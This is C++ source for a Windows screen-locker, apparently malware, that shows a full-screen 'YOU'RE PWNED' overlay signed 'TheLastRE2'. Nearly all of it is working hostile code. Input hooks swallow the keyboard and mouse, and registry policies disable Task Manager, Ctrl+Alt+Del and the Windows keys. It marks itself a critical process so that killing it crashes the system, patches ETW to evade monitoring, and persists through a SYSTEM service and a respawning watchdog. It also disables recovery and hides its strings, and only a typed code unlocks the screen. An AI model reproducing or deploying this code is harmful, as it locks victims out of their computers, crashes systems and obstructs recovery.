// ---- locker UI ------------------------------------------------------------
constexpr wchar_t kClassName[] = L"PWNED_LOCKER_WND";
HWND g_hwnd = nullptr;
HHOOK g_kb_hook = nullptr;
HHOOK g_ms_hook = nullptr;
RECT g_screen{};
std::atomic<bool> g_running{true};
std::atomic<bool> g_exiting{false};
std::string g_typed;
uint64_t g_tick = 0;

struct Column { int y; int speed; };
std::vector<Column> g_cols;
int g_col_count = 0;
std::thread g_watchdog_thread;
HANDLE g_unlock_event = nullptr;

void RestoreInput() {
    A.ClipCursor(nullptr);
    A.ShowCursor(TRUE);
    A.SwapMouseButton(FALSE);
}

void Unlock() {
    if (g_exiting.exchange(true)) return;
    g_running = false;
    if (g_watchdog_thread.joinable() && g_watchdog_thread.get_id() != std::this_thread::get_id())
        g_watchdog_thread.join();
    RestoreInput();
    RestorePolicies();
    Sys.SetCritical(false);
    std::wstring exe = SelfPath();
    std::wstring cl = OBFW(L"\"%s\" --cleanup");
    wchar_t buf[1024];
    swprintf(buf, 1024, cl.c_str(), exe.c_str());
    RunHidden(buf);
    HANDLE ev = OpenSharedEvent(S.unlock_event, EVENT_MODIFY_STATE);
    if (ev) { A.SetEvent(ev); A.CloseHandle(ev); }
    else if (g_unlock_event) A.SetEvent(g_unlock_event);
    SetThreadExecutionState(ES_CONTINUOUS);
    if (g_hwnd && IsWindow(g_hwnd)) PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        const KBDLLHOOKSTRUCT* k = reinterpret_cast<const KBDLLHOOKSTRUCT*>(lParam);
        const bool alt = (A.GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
        const bool ctrl = (A.GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
        const bool win = (A.GetAsyncKeyState(VK_LWIN) & 0x8000) || (A.GetAsyncKeyState(VK_RWIN) & 0x8000);
        if (!alt && !ctrl && !win && k->vkCode >= '0' && k->vkCode <= 'Z') {
            wchar_t ch = 0;
            BYTE state[256] = {};
            A.GetKeyboardState(state);
            if (A.ToUnicode(static_cast<UINT>(k->vkCode),
                            A.MapVirtualKeyW(k->vkCode, MAPVK_VK_TO_VSC),
                            state, &ch, 1, 0) == 1) {
                g_typed.push_back(static_cast<char>(ch));
                if (g_typed.size() > 32) g_typed.erase(0, g_typed.size() - 32);
                if (g_typed.size() >= S.unlock_code.size() &&
                    g_typed.compare(g_typed.size() - S.unlock_code.size(),
                                    S.unlock_code.size(), S.unlock_code) == 0) {
                    Unlock();
                    return 1;
                }
            }
        }
        return 1;
    }
    return A.CallNextHookEx(nullptr, nCode, wParam, lParam);
}

LRESULT CALLBACK MouseProc(int nCode, WPARAM, LPARAM) {
    if (nCode == HC_ACTION) return 1;
    return A.CallNextHookEx(nullptr, nCode, 0, 0);
}

void DrawGlowText(HDC dc, const wchar_t* text, int x, int y, int height, COLORREF color) {
    HFONT font = CreateFontW(height, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                             DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                             ANTIALIASED_QUALITY, FIXED_PITCH | FF_MODERN, L"Consolas");
    HFONT old_font = static_cast<HFONT>(SelectObject(dc, font));
    SetBkMode(dc, TRANSPARENT);
    int w = static_cast<int>(std::wcslen(text)) * height / 2;
    const int left = x - w / 2;
    SetTextColor(dc, RGB(0, 70, 18));
    TextOutW(dc, left - 3, y + 2, text, static_cast<int>(std::wcslen(text)));
    TextOutW(dc, left + 3, y - 2, text, static_cast<int>(std::wcslen(text)));
    SetTextColor(dc, color);
    TextOutW(dc, left, y, text, static_cast<int>(std::wcslen(text)));
    SelectObject(dc, old_font);
    DeleteObject(font);
}

void Render(HDC dc, int W, int H) {
    HBRUSH black = CreateSolidBrush(RGB(0, 0, 0));
    FillRect(dc, &g_screen, black);
    DeleteObject(black);

    HFONT rain_font = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                                  DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                                  NONANTIALIASED_QUALITY, FIXED_PITCH | FF_MODERN, L"Consolas");
    HFONT old = static_cast<HFONT>(SelectObject(dc, rain_font));
    SetBkMode(dc, TRANSPARENT);
    const wchar_t glyphs[] = L"01ABCDEF#$@%&*<>/\\|";
    for (int i = 0; i < g_col_count; ++i) {
        int col_x = (i * 23 + 7) % W;
        for (int r = 0; r < 12; ++r) {
            int gy = ((g_cols[i].y - r * 22) % (H + 260) + (H + 260)) % (H + 260) - 130;
            if (gy < -20 || gy > H) continue;
            int gi = static_cast<int>((g_tick / 7 + i * 13 + r * 5) % (std::wcslen(glyphs) - 1));
            SetTextColor(dc, r == 0 ? RGB(35, 220, 75) : RGB(0, 55 + (12 - r) * 7, 18));
            wchar_t g[2] = {glyphs[gi], 0};
            TextOutW(dc, col_x, gy, g, 1);
        }
    }
    SelectObject(dc, old);
    DeleteObject(rain_font);

    for (int y = 0; y < H; y += 4) {
        HBRUSH line = CreateSolidBrush(RGB(0, 14, 4));
        RECT r{0, y, W, y + 1};
        FillRect(dc, &r, line);
        DeleteObject(line);
    }

    DrawGlowText(dc, L"[ SYSTEM COMPROMISED // SESSION HIJACKED ]", W / 2, H / 4 - 90, 22, RGB(0, 190, 55));
    const int jitter = (g_tick % 47 < 3) ? ((g_tick % 2) ? 5 : -5) : 0;
    DrawGlowText(dc, L"YOU'RE PWNED", W / 2 + jitter, H / 2 - 70, 82, RGB(0, 255, 72));
    DrawGlowText(dc, L"- TheLastRE2", W / 2 - jitter, H / 2 + 35, 44, RGB(120, 255, 150));

    HFONT mono = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                             DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                             ANTIALIASED_QUALITY, FIXED_PITCH | FF_MODERN, L"Consolas");
    old = static_cast<HFONT>(SelectObject(dc, mono));
    SetBkMode(dc, TRANSPARENT);
    const wchar_t* lines[] = {
        L"> connecting to hostile host ... OK",
        L"> privilege escalation ... SYSTEM",
        L"> input filter ... ACTIVE [WH_KEYBOARD_LL / WH_MOUSE_LL]",
        L"> session policy ... LOCKED [DisableCAD / DisableTaskMgr / NoWinKeys]",
        L"> service persistence ... ARMED [AUTO_START]",
        L"> crash-on-terminate ... ARMED [indirect syscall]",
        L"> owner: TheLastRE2",
        L"> root@thelastre2:~# _"
    };
    int base_y = H * 3 / 4 - 55;
    for (int i = 0; i < 8; ++i) {
        SetTextColor(dc, i == 7 ? RGB(0, 255, 72) : RGB(0, 150, 45));
        TextOutW(dc, W / 10, base_y + i * 24, lines[i], static_cast<int>(std::wcslen(lines[i])));
    }
    if (g_tick % 30 < 18)
        TextOutW(dc, W / 10 + static_cast<int>(std::wcslen(lines[7])) * 9, base_y + 7 * 24, L"\u2588", 1);
    SelectObject(dc, old);
    DeleteObject(mono);

    HPEN pen = CreatePen(PS_SOLID, 2, RGB(0, 180, 50));
    HPEN old_pen = static_cast<HPEN>(SelectObject(dc, pen));
    Rectangle(dc, 12, 12, W - 12, H - 12);
    SelectObject(dc, old_pen);
    DeleteObject(pen);
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE:
        SetTimer(hwnd, 1, 33, nullptr);
        return 0;
    case WM_TIMER:
        ++g_tick;
        for (auto& c : g_cols) {
            c.y += c.speed;
            if (c.y > g_screen.bottom + 130) c.y = -130;
        }
        InvalidateRect(hwnd, nullptr, FALSE);
        return 0;
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(hwnd, &ps);
        int W = g_screen.right - g_screen.left;
        int H = g_screen.bottom - g_screen.top;
        HDC mem = CreateCompatibleDC(dc);
        HBITMAP bmp = CreateCompatibleBitmap(dc, W, H);
        HBITMAP old_bmp = static_cast<HBITMAP>(SelectObject(mem, bmp));
        Render(mem, W, H);
        BitBlt(dc, 0, 0, W, H, mem, 0, 0, SRCCOPY);
        SelectObject(mem, old_bmp);
        DeleteObject(bmp);
        DeleteDC(mem);
        EndPaint(hwnd, &ps);
        return 0;
    }
    case WM_QUERYENDSESSION:
        if (!g_exiting.load()) return FALSE;
        Unlock();
        return TRUE;
    case WM_ENDSESSION:
        return 0;
    case WM_CLOSE:
    case WM_DESTROY:
        if (!g_exiting.load()) { Unlock(); return 0; }
        KillTimer(hwnd, 1);
        PostQuitMessage(0);
        return 0;
    case WM_SYSCOMMAND:
        if ((wParam & 0xFFF0) == SC_CLOSE || (wParam & 0xFFF0) == SC_TASKLIST ||
            (wParam & 0xFFF0) == SC_MOVE || (wParam & 0xFFF0) == SC_SIZE ||
            (wParam & 0xFFF0) == SC_MINIMIZE || (wParam & 0xFFF0) == SC_MAXIMIZE) return 0;
        break;
    case WM_ACTIVATE:
    case WM_WINDOWPOSCHANGED:
        SetWindowPos(hwnd, HWND_TOPMOST, g_screen.left, g_screen.top,
                     g_screen.right - g_screen.left, g_screen.bottom - g_screen.top,
                     SWP_SHOWWINDOW | SWP_NOACTIVATE);
        return 0;
    default:
        break;
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

void WatchdogLoop() {
    while (g_running.load()) {
        std::this_thread::sleep_for(std::chrono::milliseconds(120));
        if (!g_running.load()) break;
        if (g_hwnd && IsWindow(g_hwnd)) {
            SetWindowPos(g_hwnd, HWND_TOPMOST, g_screen.left, g_screen.top,
                         g_screen.right - g_screen.left, g_screen.bottom - g_screen.top,
                         SWP_SHOWWINDOW | SWP_NOACTIVATE);
            SetForegroundWindow(g_hwnd);
        }
        A.ShowCursor(FALSE);
        A.ClipCursor(&g_screen);
        A.SwapMouseButton(TRUE);
        if (IsAdmin()) {
            WritePolicy(HKEY_CURRENT_USER, S.policy_system.c_str(), OBFW(L"DisableTaskMgr").c_str(), 1);
            WritePolicy(HKEY_CURRENT_USER, S.policy_explorer.c_str(), OBFW(L"NoWinKeys").c_str(), 1);
        }
    }
}

int RunChild() {
    const bool admin = IsAdmin();
    if (admin) {
        EnableDebugPrivilege();
        Sys.PatchEtw();
        WritePolicy(HKEY_LOCAL_MACHINE, OBFW(L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System").c_str(),
                    OBFW(L"DisableCAD").c_str(), 1);
        WritePolicy(HKEY_CURRENT_USER, S.policy_system.c_str(), OBFW(L"DisableTaskMgr").c_str(), 1);
        WritePolicy(HKEY_CURRENT_USER, S.policy_system.c_str(), OBFW(L"DisableLockWorkstation").c_str(), 1);
        WritePolicy(HKEY_CURRENT_USER, S.policy_explorer.c_str(), OBFW(L"NoWinKeys").c_str(), 1);
    }
    Sys.SetCritical(true);
    SetThreadExecutionState(ES_CONTINUOUS | ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED);

    g_screen.left = A.GetSystemMetrics(SM_XVIRTUALSCREEN);
    g_screen.top = A.GetSystemMetrics(SM_YVIRTUALSCREEN);
    g_screen.right = g_screen.left + A.GetSystemMetrics(SM_CXVIRTUALSCREEN);
    g_screen.bottom = g_screen.top + A.GetSystemMetrics(SM_CYVIRTUALSCREEN);
    const int W = g_screen.right - g_screen.left;
    const int H = g_screen.bottom - g_screen.top;
    g_col_count = W / 23 + 1;
    std::mt19937 rng(static_cast<unsigned>(GetTickCount64()));
    for (int i = 0; i < g_col_count; ++i)
        g_cols.push_back({static_cast<int>(rng() % (H + 260)) - 130, 2 + static_cast<int>(rng() % 5)});

    WNDCLASSEXW wc{};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = static_cast<HBRUSH>(GetStockObject(BLACK_BRUSH));
    wc.lpszClassName = kClassName;
    RegisterClassExW(&wc);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW | WS_EX_LAYERED,
                             kClassName, L"", WS_POPUP | WS_VISIBLE,
                             g_screen.left, g_screen.top, W, H,
                             nullptr, nullptr, wc.hInstance, nullptr);
    if (!g_hwnd) return 1;
    SetLayeredWindowAttributes(g_hwnd, 0, 250, LWA_ALPHA);
    SetWindowPos(g_hwnd, HWND_TOPMOST, g_screen.left, g_screen.top, W, H,
                 SWP_SHOWWINDOW | SWP_NOACTIVATE);
    SetForegroundWindow(g_hwnd);
    A.ShowCursor(FALSE);
    A.ClipCursor(&g_screen);
    A.SwapMouseButton(TRUE);

    g_kb_hook = A.SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, wc.hInstance, 0);
    g_ms_hook = A.SetWindowsHookExW(WH_MOUSE_LL, MouseProc, wc.hInstance, 0);
    g_watchdog_thread = std::thread(WatchdogLoop);

    MSG msg;
    while (true) {
        BOOL r = GetMessageW(&msg, nullptr, 0, 0);
        if (r <= 0) break;
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    g_running = false;
    if (g_watchdog_thread.joinable()) g_watchdog_thread.join();
    if (g_kb_hook) { A.UnhookWindowsHookEx(g_kb_hook); g_kb_hook = nullptr; }
    if (g_ms_hook) { A.UnhookWindowsHookEx(g_ms_hook); g_ms_hook = nullptr; }
    RestoreInput();
    RestorePolicies();
    Sys.SetCritical(false);
    SetThreadExecutionState(ES_CONTINUOUS);
    return g_exiting.load() ? 0 : 1;
}

int RunWatchdog() {
    HANDLE existing = OpenActiveMutex();
    if (existing) {
        A.CloseHandle(existing);
        return 0; // another watchdog or the SYSTEM service already owns the screen
    }
    HANDLE active = CreateActiveMutex();
    if (active && GetLastError() == ERROR_ALREADY_EXISTS) {
        A.CloseHandle(active);
        return 0;
    }
    Sys.SetCritical(true);
    g_unlock_event = CreateUnlockEvent(false);
    std::wstring exe = SelfPath();
    std::wstring args = OBFW(L"--child");
    while (true) {
        HANDLE child = nullptr;
        if (!LaunchInteractive(exe, args, &child, true)) {
            std::this_thread::sleep_for(std::chrono::milliseconds(200));
            continue;
        }
        HANDLE waits[2] = {child, g_unlock_event};
        DWORD r = A.WaitForSingleObject(waits[0], 150);
        while (r == WAIT_TIMEOUT) {
            r = WaitForMultipleObjects(2, waits, FALSE, 200);
            if (r == WAIT_OBJECT_0 + 1) {
                A.CloseHandle(child);
                A.CloseHandle(g_unlock_event);
                A.CloseHandle(active);
                return 0;
            }
        }
        A.CloseHandle(child);
        if (g_unlock_event && A.WaitForSingleObject(g_unlock_event, 0) == WAIT_OBJECT_0) {
            A.CloseHandle(g_unlock_event);
            A.CloseHandle(active);
            return 0;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(120));
    }
}

// ---- SYSTEM service -------------------------------------------------------
SERVICE_STATUS g_svc_state{};
std::atomic<bool> g_svc_stop{false};

void WINAPI ServiceHandler(DWORD ctrl) {
    if (ctrl == SERVICE_CONTROL_STOP || ctrl == SERVICE_CONTROL_SHUTDOWN) {
        if (ctrl == SERVICE_CONTROL_STOP) g_svc_stop = true;
    }
}

void WINAPI ServiceMain(DWORD, LPWSTR*) {
    g_svc_status = A.RegisterServiceCtrlHandlerW(S.service_name.c_str(), ServiceHandler);
    g_svc_state.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_svc_state.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    g_svc_state.dwCurrentState = SERVICE_START_PENDING;
    if (g_svc_status) A.SetServiceStatus(g_svc_status, &g_svc_state);

    EnableDebugPrivilege();
    Sys.PatchEtw();
    Sys.SetCritical(true);
    HANDLE unlock = CreateSharedEvent(S.unlock_event, false);
    g_svc_state.dwCurrentState = SERVICE_RUNNING;
    if (g_svc_status) A.SetServiceStatus(g_svc_status, &g_svc_state);

    std::wstring exe = S.hidden_file;
    if (GetFileAttributesW(exe.c_str()) == INVALID_FILE_ATTRIBUTES) exe = SelfPath();
    std::wstring args = OBFW(L"--watchdog");
    bool unlocked = false;

    while (!g_svc_stop.load()) {
        if (unlock && A.WaitForSingleObject(unlock, 200) == WAIT_OBJECT_0) { unlocked = true; break; }
        HANDLE child = nullptr;
        if (LaunchInteractive(exe, args, &child)) {
            HANDLE waits[2] = {child, unlock};
            DWORD r = WaitForMultipleObjects(2, waits, FALSE, 500);
            A.CloseHandle(child);
            if (r == WAIT_OBJECT_0 + 1) { unlocked = true; break; }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(200));
    }
    if (unlocked) CleanupAll(); // SYSTEM can remove service + restore BCD/WinRE fully
    if (unlock) A.CloseHandle(unlock);
    Sys.SetCritical(false);
    g_svc_state.dwCurrentState = SERVICE_STOPPED;
    if (g_svc_status) A.SetServiceStatus(g_svc_status, &g_svc_state);
}

int RunService() {
    SERVICE_TABLE_ENTRYW table[] = {
        { const_cast<LPWSTR>(S.service_name.c_str()), ServiceMain },
        { nullptr, nullptr }
    };
    return A.StartServiceCtrlDispatcherW(table) ? 0 : 5;
}

// ---- elevated bootstrap ---------------------------------------------------
int RunElevated() {
    HANDLE ev = CreateSharedEvent(S.elevated_event, true);
    if (ev) A.SetEvent(ev);
    EnableDebugPrivilege();
    Sys.PatchEtw();
    Sys.SetCritical(true);

    std::wstring exe = SelfPath();
    std::wstring target = S.hidden_file;
    if (GetFileAttributesW(target.c_str()) == INVALID_FILE_ATTRIBUTES) target = exe;
    InstallPersistence(exe, target);
    DisableRecovery();
    LaunchInteractive(target, OBFW(L"--watchdog"), nullptr, true);
    if (ev) A.CloseHandle(ev);
    return 0;
}

} // namespace

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int) {
    (void)hInst;
    InitStrings();
    InitApi();
    Sys.Init();

    int argc = 0;
    LPWSTR* argv = A.CommandLineToArgvW(A.GetCommandLineW(), &argc);
    bool elevated = false, watchdog = false, child = false, service = false, cleanup = false, no_elev = false;
    for (int i = 1; i < argc; ++i) {
        if (std::wcscmp(argv[i], OBFW(L"--elevated").c_str()) == 0) elevated = true;
        else if (std::wcscmp(argv[i], OBFW(L"--watchdog").c_str()) == 0) watchdog = true;
        else if (std::wcscmp(argv[i], OBFW(L"--child").c_str()) == 0) child = true;
        else if (std::wcscmp(argv[i], OBFW(L"--service").c_str()) == 0) service = true;
        else if (std::wcscmp(argv[i], OBFW(L"--cleanup").c_str()) == 0) cleanup = true;
        else if (std::wcscmp(argv[i], OBFW(L"--noelev").c_str()) == 0) no_elev = true;
    }
    if (argv) LocalFree(argv);

    if (cleanup) { CleanupAll(); return 0; }
    if (elevated) return RunElevated();
    if (service) return RunService();
    if (watchdog) return RunWatchdog();
    if (child) return RunChild();

    // Clear stale signals before a fresh launch; watchers never reset a live unlock.
    HANDLE elev_reset = CreateSharedEvent(S.elevated_event, false);
    if (elev_reset) A.ResetEvent(elev_reset);
    HANDLE unlock_reset = CreateSharedEvent(S.unlock_event, false);
    if (unlock_reset) { A.ResetEvent(unlock_reset); A.CloseHandle(unlock_reset); }

    std::wstring exe = SelfPath();
    bool ok = false;
    if (!no_elev) ok = TryElevate(exe);
    if (elev_reset) A.CloseHandle(elev_reset);
    if (ok) return 0;

    // Degraded path: no elevation obtained, keep the full interactive lock.
    g_unlock_event = CreateUnlockEvent(false);
    std::wstring args = OBFW(L"--watchdog");
    LaunchInteractive(exe, args, nullptr, true);
    return 0;
}
